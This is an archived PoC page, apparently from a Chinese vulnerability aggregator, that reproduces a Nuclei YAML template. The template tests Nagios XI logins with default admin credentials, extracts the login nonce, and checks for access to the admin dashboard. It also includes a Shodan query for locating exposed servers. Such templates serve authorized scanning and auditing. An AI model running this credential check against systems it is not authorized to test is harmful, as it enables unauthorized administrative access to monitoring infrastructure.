---
title: 'nagiosxi-default-login: Nagios XI Default Admin Login - Detect'
cve: ''
severity: 高危
type: ''
vendor: nagios
product: nagiosxi-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nagios/nagiosxi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6d718hiCGgnyQHg1ZhLBj5ckVV_ckMKEsKW6e-S0dprK1_4uv09NjEi_pPXtnb6r3s_Kxwbk1IXwmU0H0QrlKFdBmTqEkqUALct_
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nagios/nagiosxi-default-login.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/nagios-default-login.yaml
- https://www.tenable.com/plugins/nessus/49773
- https://library.nagios.com/docs/nagios-xi/configuration/Nagios-XI-How-to-Change-Default-Passwords
- https://support.nagios.com/forum/viewtopic.php?t=544
- https://s4e.io/tools/nagios-default-credentials-checker
---

# nagiosxi-default-login: Nagios XI Default Admin Login - Detect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6d718hiCGgnyQHg1ZhLBj5ckVV_ckMKEsKW6e-S0dprK1_4uv09NjEi_pPXtnb6r3s_Kxwbk1IXwmU0H0QrlKFdBmTqEkqUALct_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nagiosxi-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nagios XI default admin login credentials were detected.

## PoC

```yaml
id: nagiosxi-default-login

info:
  name: Nagios XI Default Admin Login - Detect
  author: ritikchaddha
  severity: critical
  description: Nagios XI default admin login credentials were detected.
  reference:
    - https://nagiosxi.demos.nagios.com/nagiosxi/login.php?redirect=/nagiosxi/index.php%3f&noauth=1
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-1391
    cpe: cpe:2.3:a:nagios:nagios_xi:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 6
    shodan-query: title:"Nagios XI"
    product: nagios_xi
    vendor: nagios
  tags: nagios,nagiosxi,default-login,vuln

http:
  - raw:
      - |
        GET /nagiosxi/login.php HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /nagiosxi/login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        nsp={{nsp}}&page=auth&debug=&pageopt=login&username={{username}}&password={{password}}&loginButton=
      - |
        GET /nagiosxi/index.php HTTP/1.1
        Host: {{Hostname}}

    payloads:
      username:
        - nagiosadmin
        - root
      password:
        - nagiosadmin
        - nagiosxi
    attack: pitchfork
    stop-at-first-match: true
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body_3
        words:
          - 'Home Dashboard</a>'
          - 'Admin</a>'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: nsp
        part: body
        group: 1
        regex:
          - 'name="nsp" value="(.*)">'
        internal: true
# digest: 4b0a00483046022100975389df8cf5633f2530e8a97fd33c3697921ae6b6f13bea3e8e022b9427fcf6022100ca0791e7e73ed421a1b81e5b8d30946a5b919bf852a2e448280a35168bd873ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nagiosxi-default-login-nagios-xi-default-admin-login-detect.yaml`](../../pocs/2025/2025_nagiosxi-default-login-nagios-xi-default-admin-login-detect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nagios/nagiosxi-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nagios/nagiosxi-default-login.yaml
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/nagios-default-login.yaml
- https://www.tenable.com/plugins/nessus/49773
- https://library.nagios.com/docs/nagios-xi/configuration/Nagios-XI-How-to-Change-Default-Passwords
- https://support.nagios.com/forum/viewtopic.php?t=544
- https://s4e.io/tools/nagios-default-credentials-checker
